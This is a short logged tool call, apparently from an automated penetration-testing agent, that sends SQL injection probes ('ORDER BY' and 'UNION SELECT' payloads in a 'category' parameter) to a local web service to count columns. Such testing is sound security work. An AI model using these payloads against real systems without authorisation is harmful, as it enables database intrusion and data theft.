# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"orderby2","params":{"query":{"category":"Tech' ORDER BY 2-- -"},"regexp-match":"Error in query|\u003ch2\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认列数上界","tool_name":"do_http_request"},{"identifier":"orderby1","params":{"query":{"category":"Tech' ORDER BY 1-- -"},"regexp-match":"Error in query|\u003ch2\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"确认注入点可拼接","tool_name":"do_http_request"},{"identifier":"union1","params":{"query":{"category":"Tech' UNION SELECT 1-- -"},"regexp-match":"Error in query|\u003ch2\u003e|\u003cp\u003e","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"测试 1 列 UNION","tool_name":"do_http_request"}],"identifier":"sqli_colcount5"}
```

